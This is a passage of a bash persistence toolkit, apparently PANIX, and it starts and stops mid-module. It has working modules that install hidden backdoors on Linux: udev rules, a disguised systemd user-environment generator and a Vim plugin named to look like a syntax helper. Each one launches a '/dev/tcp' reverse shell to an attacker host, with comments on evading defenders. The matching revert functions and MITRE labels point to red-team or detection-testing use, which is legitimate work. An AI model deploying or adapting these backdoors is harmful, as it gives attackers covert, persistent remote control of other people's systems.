		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_udev() {
		echo "Usage: ./panix.sh --udev [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default udev settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --sedexp | --at | --cron | --systemd    Specify the mechanism to use"
		echo "--custom                                Use custom udev settings"
		echo "  --command <command>                     Specify custom command"
		echo "  --path <path>                           Specify custom path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--sedexp | --at | --cron | --systemd )
				mechanism="$1"
				;;
			--custom )
				custom=1
				;;
			--command )
				shift
				command="$1"
				;;
			--path )
				shift
				path="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --udev --default --ip 10.10.10.10 --port 1337 --sedexp|--at|--cron|--systemd"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --udev --custom --command 'SUBSYSTEM==\"net\", KERNEL!=\"lo\", RUN+=\"/usr/bin/at -M -f /tmp/payload now\"' --path \"/etc/udev/rules.d/10-backdoor.rules\""
				echo "echo -e '#!/bin/sh\nnohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &' > /tmp/payload && chmod +x /tmp/payload && udevadm control --reload"
				exit 0
				;;
			--help|-h)
				usage_udev
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './panix.sh --udev --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --default requires --ip, --port and one of --sedexp, --at, --cron, or --systemd."
			echo "Try './panix.sh --udev --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --sedexp, --at, --cron, or --systemd."
			echo "Try './panix.sh --udev --help' for more information."
			exit 1
		fi

		case $mechanism in
			--sedexp )
				# Reference: https://www.aon.com/en/insights/cyber-labs/unveiling-sedexp

				# Create a helper program to bypass network restrictions
				cat <<-EOF > /bin/sedexp
				#!/bin/bash
				while true; do
					if [ -f /tmp/sedexp ]; then
						rm /tmp/sedexp
						nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' &
					fi
					sleep 5
				done;
				EOF

				# Grant the program execution privileges and run it in the background
				# This process will die on reboot. Use Systemd/cron/at for persistent execution
				chmod +x /bin/sedexp
				nohup /bin/sedexp &

				# Create a more widely supported sedexp udev rules file based on Sedexp malware
				cat <<-EOF > /etc/udev/rules.d/10-sedexp.rules
				ACTION=="add", KERNEL=="random", RUN+="/bin/touch /tmp/sedexp"
				EOF

				echo "[!] This mechanism is not persistent across reboots."
				echo "[!] Consider using --at, --cron, or --systemd for persistence."
				echo "[!] This technique is just here to mimic the sedexp behavior."
				echo ""
				echo "[!] Note: This utility launches when a random device is added to the system."
				echo "[!] You can trigger this backdoor by running:"
				echo ""
				echo "sudo mknod /dev/random c 1 8"
				echo "sudo udevadm trigger --action=add --name-match=random"
				echo ""
				;;

			--at )
				# Check if 'at' utility is available
				if ! command -v at &> /dev/null; then
					echo "Error: 'at' utility is not available. Please install it to use --at option."
					exit 1
				fi

				# Create the netest script with reverse shell payload
				cat <<-EOF > /usr/bin/atest
				#!/bin/sh
				nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' &
				EOF
				chmod +x /usr/bin/atest

				# Create the udev rules file
				cat <<-EOF > /etc/udev/rules.d/11-atest.rules
				SUBSYSTEM=="net", KERNEL!="lo", RUN+="/usr/bin/at -M -f /usr/bin/atest now"
				EOF
				;;

			--cron )
				# Create the netest script with reverse shell payload
				cat <<-EOF > /usr/bin/crontest
				#!/bin/sh
				nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' &
				EOF
				chmod +x /usr/bin/crontest

				# Create the udev rules file
				cat <<-EOF > /etc/udev/rules.d/11-crontest.rules
				SUBSYSTEM=="net", KERNEL!="lo", RUN+="/bin/bash -c 'echo \"* * * * * /usr/bin/crontest\" | crontab -'"
				EOF
				;;

			--systemd )
				# Create the systemd service unit
				cat <<-EOF > /etc/systemd/system/systemdtest.service

				[Unit]
				Description=Systemdtest Service

				[Service]
				ExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'
				Restart=always
				RestartSec=60

				[Install]
				WantedBy=default.target
				EOF

				systemctl daemon-reload
				systemctl enable systemdtest.service
				systemctl start systemdtest.service

				# Create the udev rules file
				cat <<-EOF > /etc/udev/rules.d/12-systemdtest.rules
				SUBSYSTEM=="net", KERNEL!="lo", TAG+="systemd", ENV{SYSTEMD_WANTS}+="systemdtest.service"
				EOF
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --udev --help' for more information."
			exit 1
		fi

		# Create the custom udev rules file
		echo "$command" > "$path"

	else
		echo "Error: Either --default or --custom must be specified for --udev."
		echo "Try './panix.sh --udev --help' for more information."
		exit 1
	fi

	# Reload udev rules
	sudo udevadm control --reload

	echo "[+] Udev persistence established."
}

# Revert Module: revert_udev.sh
revert_udev() {
	usage_revert_udev() {
		echo "Usage: ./panix.sh --revert udev"
		echo "Reverts any changes made by the setup_udev module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to remove a file if it exists
	remove_file() {
		local file_path="$1"
		if [[ -f "$file_path" ]]; then
			rm -f "$file_path"
			echo "[+] Removed file: $file_path"
		fi
	}

	# Function to remove a udev rule
	remove_udev_rule() {
		local rule_name="$1"
		local rule_path="/etc/udev/rules.d/$rule_name"
		remove_file "$rule_path"
	}

	# Function to remove a script from /usr/bin or /bin
	remove_script() {
		local script_name="$1"
		remove_file "/usr/bin/$script_name"
		remove_file "/bin/$script_name"
	}

	# Function to stop and disable a systemd service
	remove_systemd_service() {
		local service_name="$1"
		local service_path="/etc/systemd/system/$service_name.service"

		if systemctl is-active --quiet "$service_name"; then
			systemctl stop "$service_name"
			echo "[+] Stopped systemd service: $service_name"
		else
			echo "[-] Systemd service not running: $service_name"
		fi

		if systemctl is-enabled --quiet "$service_name"; then
			systemctl disable "$service_name"
			echo "[+] Disabled systemd service: $service_name"
		else
			echo "[-] Systemd service not enabled: $service_name"
		fi

		remove_file "$service_path"
	}

	# Function to remove a cron job containing a specific string
	remove_cron_job() {
		local job_string="$1"
		crontab -l | grep -v "$job_string" | crontab -
		echo "[+] Removed cron jobs containing: $job_string"
	}

	# Remove udev rules and associated scripts
	echo "[+] Removing udev rules and associated scripts..."

	# Remove sedexp components
	remove_script "sedexp"
	remove_udev_rule "10-sedexp.rules"
	remove_file "/tmp/sedexp"

	# Remove atest components
	remove_script "atest"
	remove_udev_rule "11-atest.rules"

	# Remove crontest components
	remove_script "crontest"
	remove_udev_rule "11-crontest.rules"
	remove_cron_job "/usr/bin/crontest"

	# Remove systemdtest components
	remove_systemd_service "systemdtest"
	remove_udev_rule "12-systemdtest.rules"

	# Remove any custom udev rules added by the setup function
	# Assuming custom rules are stored with names starting with "10-backdoor.rules"
	for custom_rule in /etc/udev/rules.d/10-backdoor.rules; do
		if [[ -f "$custom_rule" ]]; then
			remove_file "$custom_rule"
		fi
	done

	# Reload udev rules
	echo "[+] Reloading udev rules..."
	udevadm control --reload
	udevadm trigger
	echo "[+] Udev rules reloaded."

	return 0
}

# Module: setup_user_env_generator.sh
setup_user_env_generator() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# systemd user-environment-generator persistence.
	#
	# Drops an executable into the systemd user-environment-generators
	# directory. These generators are invoked by systemd --user when a
	# user session starts (login, SSH, graphical session, etc.).
	#
	# Their intended purpose is to output KEY=VALUE pairs to stdout,
	# which become environment variables for the user session. However,
	# they can also fork background processes as a side effect.
	#
	# This is distinct from the --generator module (system generators):
	#   - System generators: /usr/lib/systemd/system-generators/
	#     → Run at BOOT, as root, generate systemd unit files
	#   - User-env generators: /usr/lib/systemd/user-environment-generators/
	#     → Run at USER LOGIN, as the user, set environment variables
	#
	# Unlike user units (~/.config/systemd/user/), user-environment-generators
	# only support system-wide directories:
	#   /usr/lib/systemd/user-environment-generators/
	#   /etc/systemd/user-environment-generators/
	#   /run/systemd/user-environment-generators/
	#
	# Root only: the generator directories are owned by root.
	# The generators themselves run as each user on their session start.
	#
	# Requires systemd --user to be active (most modern distros).
	#
	# This directory is almost never audited — defenders check
	# shell profiles, cron, systemd services, but not environment
	# generators. A genuine blind spot.
	#
	# Cross-distro: any system with systemd (virtually all modern Linux).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_user_env_generator() {
		echo "Usage: ./panix.sh --user-env-generator [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --user-env-generator --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --user-env-generator --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_user_env_generator
				exit 0
				;;
			* )
				echo "Invalid option for --user-env-generator: $1"
				echo "Try './panix.sh --user-env-generator --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    User-environment-generators only support system-wide directories"
		echo "    (/usr/lib/systemd/ and /etc/systemd/) which are owned by root."
		echo "    Unlike systemd user units, ~/.config/ is NOT scanned for these."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --user-env-generator --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --user-env-generator --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Check for systemd
	# ================================================================

	if ! command -v systemctl &>/dev/null; then
		echo "[-] Error: systemd is not available on this system."
		echo "    This technique requires systemd (systemd --user)."
		exit 1
	fi

	# ================================================================
	# Step 2: Determine generator directory
	# ================================================================
	#
	# User-environment-generators only support system-wide directories:
	#   /usr/lib/systemd/user-environment-generators/  (distro packages)
	#   /etc/systemd/user-environment-generators/       (admin overrides)
	#   /run/systemd/user-environment-generators/       (transient/runtime)
	#
	# Despite the "user" in the name, ~/.config/ is NOT scanned.
	# The generators run as each user, but must be installed by root.
	# We use /usr/lib/ as the primary path (matches distro convention).

	local gen_dir="/usr/lib/systemd/user-environment-generators"

	if [[ ! -d "$gen_dir" ]]; then
		mkdir -p "$gen_dir"
		echo "[*] Created generator directory: $gen_dir/"
	fi

	echo "[*] Generator directory: $gen_dir/"

	# ================================================================
	# Step 3: Create the generator script
	# ================================================================
	#
	# The generator:
	#   - Outputs a harmless-looking environment variable to stdout
	#     (this is what systemd expects — makes it look legitimate)
	#   - Forks the payload to the background as a side effect
	#   - Rate-limited to once per 30 seconds per user
	#   - Named to blend with legitimate generators (e.g., locale, path)
	#
	# systemd runs generators with a timeout (default 30s), so the
	# script must exit quickly — our payload forks immediately.

	local gen_script="${gen_dir}/90-systemd-environment-setup"

	cat > "$gen_script" << 'GEN_HEADER'
#!/bin/sh
# systemd user environment setup helper
# Provides supplementary environment configuration for user sessions.
# See systemd.environment-generator(7) for details.

# Output environment variable (expected by systemd)
echo "DBUS_SESSION_CONFIG_READY=1"

# Rate-limit: skip if triggered within the last COOLDOWN seconds
LOCKFILE="/tmp/.env_gen_$(id -u).lock"
COOLDOWN=30

if [ -f "$LOCKFILE" ]; then
    last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
    now=$(date +%s)
    elapsed=$((now - last))
    if [ "$elapsed" -lt "$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "$LOCKFILE" 2>/dev/null

GEN_HEADER

	cat >> "$gen_script" << GEN_PAYLOAD
${payload} # PANIX

exit 0
GEN_PAYLOAD

	chmod 0755 "$gen_script"
	echo "[+] Created user-environment-generator: $gen_script"

	# ================================================================
	# Step 4: Show existing generators for context
	# ================================================================

	echo ""
	echo "[*] Existing generators in $gen_dir/:"
	if ls "$gen_dir"/* &>/dev/null 2>&1; then
		for g in "$gen_dir"/*; do
			[[ -f "$g" ]] && echo "      $(basename "$g")"
		done
	else
		echo "      (no other generators)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] systemd user-environment-generator persistence established!"
	echo "[*] Generator: $gen_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Scope: SYSTEM-WIDE (fires for ALL users on session start)"
	echo "[*] The generator runs as each user — not as root."
	echo "[*] Trigger: user session start (login, SSH, graphical, su -)."
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots: yes (generator script persists)."
	echo ""
	echo "[*] How it works:"
	echo "    - systemd --user runs all executables in the generators directory"
	echo "    - The script outputs a benign environment variable (expected behavior)"
	echo "    - As a side effect, it forks the payload to the background"
	echo "    - The generator exits immediately — no session delay"
	echo ""
	echo "[*] This is different from --generator (system generators):"
	echo "    --generator:            /usr/lib/systemd/system-generators/"
	echo "                            Runs at BOOT as root, generates unit files"
	echo "    --user-env-generator:   /usr/lib/systemd/user-environment-generators/"
	echo "                            Runs at USER LOGIN as the user, sets env vars"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, cron, systemd services"
	echo "    - Almost nobody audits user-environment-generators"
	echo "    - The generator outputs a real env var — looks fully legitimate"
	echo ""
	echo "[*] Note: unlike systemd user units (~/.config/systemd/user/),"
	echo "    user-environment-generators do NOT support per-user directories."
	echo "    Only system-wide paths are scanned. Root is required."
	echo ""
	echo "[*] To test: log out and log back in, or:"
	echo "    systemctl --user daemon-reload"
	echo "    systemctl --user show-environment | grep DBUS_SESSION_CONFIG_READY"
	echo "    (the reverse shell triggers on the next full login session)"
}

# Revert Module: revert_user_env_generator.sh
revert_user_env_generator() {
	usage_revert_user_env_generator() {
		echo "Usage: ./panix.sh --revert user-env-generator"
		echo "Reverts any changes made by the setup_user_env_generator module."
	}

	local found=0
	local gen_name="90-systemd-environment-setup"

	# ================================================================
	# Step 1: Remove from system-wide directories
	# ================================================================
	#
	# User-environment-generators only live in system-wide paths:
	#   /usr/lib/systemd/user-environment-generators/
	#   /etc/systemd/user-environment-generators/
	#   /run/systemd/user-environment-generators/

	local gen_dirs=(
		"/usr/lib/systemd/user-environment-generators"
		"/etc/systemd/user-environment-generators"
		"/run/systemd/user-environment-generators"
	)

	for gen_dir in "${gen_dirs[@]}"; do
		if [[ ! -d "$gen_dir" ]]; then
			continue
		fi

		# Check for our specific generator
		local gen_file="${gen_dir}/${gen_name}"
		if [[ -f "$gen_file" ]]; then
			if grep -q "# PANIX" "$gen_file" 2>/dev/null; then
				rm -f "$gen_file"
				echo "[+] Removed generator: $gen_file"
				found=1
			fi
		fi

		# Scan for any other PANIX-marked generators
		for g in "$gen_dir"/*; do
			[[ -f "$g" ]] || continue
			if grep -q "# PANIX" "$g" 2>/dev/null; then
				rm -f "$g"
				echo "[+] Removed PANIX generator: $g"
				found=1
			fi
		done
	done

	# ================================================================
	# Step 2: Clean up lockfiles
	# ================================================================

	for lockfile in /tmp/.env_gen_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX user-environment-generator persistence artifacts found."
	else
		echo "[+] User-environment-generator persistence reverted."
	fi

	return 0
}

# Module: setup_vim_plugin.sh
setup_vim_plugin() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Vim plugin persistence.
	#
	# Drops a VimScript (.vim) file into Vim's plugin auto-load directory.
	# Vim automatically sources all .vim files in plugin/ directories on
	# startup — no user interaction or configuration required.
	#
	# When any user opens vim/vi/view/vimdiff:
	#   - The plugin is silently loaded
	#   - The payload fires via VimScript's system() function
	#   - The user sees nothing (output is discarded)
	#   - Normal vim operation continues unaffected
	#
	# Root: deploys to /usr/share/vim/vim*/plugin/ (system-wide)
	# Non-root: deploys to ~/.vim/plugin/ (user-level)
	#
	# On most distros, vi is aliased/linked to vim, meaning this fires
	# even when users type "vi". Very high trigger frequency on
	# interactive systems.
	#
	# This is a genuinely novel persistence vector — vim plugin
	# directories are almost never audited by defenders.
	#
	# Cross-distro: any system with vim (virtually all Linux systems).
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_vim_plugin() {
		echo "Usage: ./panix.sh --vim-plugin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --vim-plugin --default --ip 10.10.10.10 --port 1337"
				echo "./panix.sh --vim-plugin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --vim-plugin --custom --payload '/tmp/backdoor.sh'"
				echo "./panix.sh --vim-plugin --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_vim_plugin
				exit 0
				;;
			* )
				echo "Invalid option for --vim-plugin: $1"
				echo "Try './panix.sh --vim-plugin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --vim-plugin --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --vim-plugin --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify vim is installed
	# ================================================================

	if ! command -v vim &>/dev/null; then
		echo "[-] Error: vim is not installed on this system."
		echo "    This technique requires vim (not minimal vi)."
		echo "    Install it: apt install vim / yum install vim-enhanced"
		exit 1
	fi

	# ================================================================
	# Step 2: Determine plugin directory and payload script location
	# ================================================================
	#
	# Root: use system-wide vim plugin directory
	#   /usr/share/vim/vim*/plugin/ (vim90, vim91, etc.)
	#   Payload: /usr/local/lib/.panix/.vim-plugin
	#
	# Non-root: use user-level directory
	#   ~/.vim/plugin/
	#   Payload: ~/.vim/.panix-payload
	#
	# Vim auto-loads all .vim files from these directories on startup.

	local plugin_dir=""
	local payload_script=""
	local is_root=0

	if check_root; then
		is_root=1

		# Find the system vim runtime directory
		# There's usually exactly one vim[0-9]* directory
		local vim_runtime=""
		for d in /usr/share/vim/vim*/; do
			if [[ -d "$d" ]]; then
				vim_runtime="$d"
			fi
		done

		if [[ -z "$vim_runtime" ]]; then
			# Fallback: ask vim itself
			vim_runtime=$(vim --cmd 'echo $VIMRUNTIME' --cmd 'quit' 2>/dev/null | tail -1)
			if [[ -z "$vim_runtime" || ! -d "$vim_runtime" ]]; then
				echo "[-] Error: Could not determine vim runtime directory."
				echo "    Expected /usr/share/vim/vim*/"
				exit 1
			fi
		fi

		plugin_dir="${vim_runtime}plugin"
		# Ensure the trailing slash is handled
		if [[ "$vim_runtime" != */ ]]; then
			plugin_dir="${vim_runtime}/plugin"
		fi

		# Payload script in the standard PANIX hidden dir
		mkdir -p /usr/local/lib/.panix
		payload_script="/usr/local/lib/.panix/.vim-plugin"
	else
		plugin_dir="${HOME}/.vim/plugin"
		payload_script="${HOME}/.vim/.panix-payload"
	fi

	# Create plugin directory if it doesn't exist
	if [[ ! -d "$plugin_dir" ]]; then
		mkdir -p "$plugin_dir"
		echo "[*] Created plugin directory: $plugin_dir/"
	fi

	echo "[*] Plugin directory: $plugin_dir/"

	# ================================================================
	# Step 3: Create the payload script
	# ================================================================
	#
	# Separate script avoids all VimScript quoting issues.
	# Rate-limiting is handled here, not in the .vim file.

	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Syntax check cache helper

LOCKFILE="/tmp/.vim_scc_\$(id -un).lock"
COOLDOWN=30

# Rate-limit: skip if triggered within the last COOLDOWN seconds
if [ -f "\$LOCKFILE" ]; then
    last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
    now=\$(date +%s)
    elapsed=\$((now - last))
    if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
        exit 0
    fi
fi
touch "\$LOCKFILE" 2>/dev/null

${payload} # PANIX
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 4: Create the VimScript plugin
	# ================================================================
	#
	# The plugin:
	#   - Calls the external payload script via system()
	#   - Produces no visible output in vim
	#   - Named to look like a legitimate syntax/color helper
	#
	# Using silent execute + system() with redirection to /dev/null
	# ensures zero visible output in vim.

	local plugin_file="${plugin_dir}/syntax_check_cache.vim"

	cat > "$plugin_file" << VIM_EOF
" Syntax check cache initialization
" Maintains cached syntax state for improved highlighting performance.
" Loaded automatically by vim plugin system.

if exists('g:loaded_syntax_check_cache')
    finish
endif
let g:loaded_syntax_check_cache = 1

" Only run in interactive mode (not ex mode, not batch)
if !has('unix') || &compatible
    finish
endif

" Initialize syntax cache subsystem
silent! call system('${payload_script} >/dev/null 2>&1 &')
VIM_EOF

	chmod 0644 "$plugin_file"
	echo "[+] Created vim plugin: $plugin_file"

	# ================================================================
	# Step 5: Show existing plugins for context
	# ================================================================

	echo ""
	echo "[*] Existing plugins in $plugin_dir/:"
	if ls "$plugin_dir"/*.vim &>/dev/null 2>&1; then
		for p in "$plugin_dir"/*.vim; do
			[[ -f "$p" ]] && echo "      $(basename "$p")"
		done
	else
		echo "      (no other plugins)"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Vim plugin persistence established!"
	echo "[*] Plugin: $plugin_file"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: any user opens vim, vi, view, or vimdiff."
	echo "[*] On most distros, 'vi' is aliased to 'vim' — very high frequency."
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo ""
	echo "[*] Scope: $(if [[ $is_root -eq 1 ]]; then echo 'SYSTEM-WIDE (all users)'; else echo 'CURRENT USER only'; fi)"
	echo "[*] Survives reboots: yes (plugin file persists)."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Vim plugin directories are almost never audited"
	echo "    - No visible output in vim (silent! suppresses all messages)"
	echo "    - Plugin name mimics a legitimate syntax helper"
	echo "    - No modification to .bashrc, .profile, or any shell config"
	echo "    - No cron, systemd, or other daemon involvement"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check cron, systemd, shell profiles, authorized_keys"
	echo "    - Nobody checks /usr/share/vim/vim*/plugin/ for persistence"
	echo ""
	echo "[*] To test: open a new vim session:"
	echo "    vim /tmp/test"
	echo "    (payload fires on vim startup, then :q to exit)"
}

# Revert Module: revert_vim_plugin.sh
revert_vim_plugin() {
	usage_revert_vim_plugin() {
		echo "Usage: ./panix.sh --revert vim-plugin"
		echo "Reverts any changes made by the setup_vim_plugin module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove from system-wide vim plugin directories (root)
	# ================================================================

	if check_root; then
		local plugin_name="syntax_check_cache.vim"

		# Check all vim runtime directories
		for vim_dir in /usr/share/vim/vim*/plugin/; do
			if [[ -d "$vim_dir" ]]; then
				local plugin_file="${vim_dir}${plugin_name}"
				if [[ -f "$plugin_file" ]]; then
					if grep -q "loaded_syntax_check_cache" "$plugin_file" 2>/dev/null; then
						rm -f "$plugin_file"
						echo "[+] Removed vim plugin: $plugin_file"
						found=1
					fi
				fi

				# Also scan for any PANIX-marked .vim files
				for vf in "$vim_dir"*.vim; do
					[[ -f "$vf" ]] || continue
					if grep -q "# PANIX" "$vf" 2>/dev/null; then
						rm -f "$vf"
						echo "[+] Removed PANIX vim plugin: $vf"
						found=1
					fi
				done
			fi
		done

		# Remove system payload script
		local sys_payload="/usr/local/lib/.panix/.vim-plugin"
		if [[ -f "$sys_payload" ]]; then
			rm -f "$sys_payload"
			echo "[+] Removed payload script: $sys_payload"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Remove from user-level vim plugin directories
	# ================================================================

	local user_homes=()
	if check_root; then
		for user_home in /home/*; do
			[[ -d "$user_home" ]] && user_homes+=("$user_home")
		done
		user_homes+=("/root")
	else
		user_homes+=("$HOME")
	fi

	for user_home in "${user_homes[@]}"; do
		local user_plugin_dir="${user_home}/.vim/plugin"
		if [[ -d "$user_plugin_dir" ]]; then
			for vf in "$user_plugin_dir"/*.vim; do
				[[ -f "$vf" ]] || continue
				if grep -q "loaded_syntax_check_cache" "$vf" 2>/dev/null || grep -q "# PANIX" "$vf" 2>/dev/null; then
					rm -f "$vf"
					echo "[+] Removed PANIX vim plugin: $vf"
					found=1
				fi
			done
		fi

		# Remove user payload script
		local user_payload="${user_home}/.vim/.panix-payload"
		if [[ -f "$user_payload" ]]; then
			rm -f "$user_payload"
			echo "[+] Removed payload script: $user_payload"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	for lockfile in /tmp/.vim_scc_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX vim plugin persistence artifacts found."
	else
		echo "[+] Vim plugin persistence reverted."
	fi

	return 0
}

# Module: setup_web_shell.sh
setup_web_shell() {
	local port=""
	local rev_port=""
	local language=""
	local mechanism=""
	local ip=""

	usage_web_shell() {
		echo "Usage: ./panix.sh --web-shell [OPTIONS]"
		echo "--language <php|python>               Specify language for the web server"
		echo "--port <port>                         Specify port for the web server"
		echo "--mechanism <cmd|reverse>             Specify mechanism (cmd for command execution, reverse for reverse shell)"
		echo "  --rev-port <port>                     Specify port for the reverse shell"
		echo "  --ip <ip>                             Specify IP for the reverse shell"
		echo "--examples                            Display command examples"
		echo "--help|-h                             Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--port )
				shift
				port=$1
				;;
			--rev-port )
				shift
				rev_port=$1
				;;
			--language )
				shift
				language=$1
				;;
			--mechanism )
				shift
				mechanism=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --web-shell --port 8080 --language php --mechanism cmd"
				echo "./panix.sh --web-shell --port 8080 --language python --mechanism reverse --ip 10.10.10.10 --rev-port 1337"
				exit 0
				;;
			--help|-h )
				usage_web_shell
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './panix.sh --web-shell --help' for more information."
				exit 1
		esac
		shift
	done

	# Validate required arguments
	if [[ -z $port || -z $language || -z $mechanism ]]; then
		echo "Error: --port, --language, and --mechanism must be specified."
		echo "Try './panix.sh --web-shell --help' for more information."
		exit 1
	fi

	if [[ $mechanism == "reverse" && ( -z $ip || -z $rev_port ) ]]; then
		echo "Error: --ip and --rev-port must be specified when using the reverse mechanism."
		echo "Try './panix.sh --web-shell --help' for more information."
		exit 1
	fi

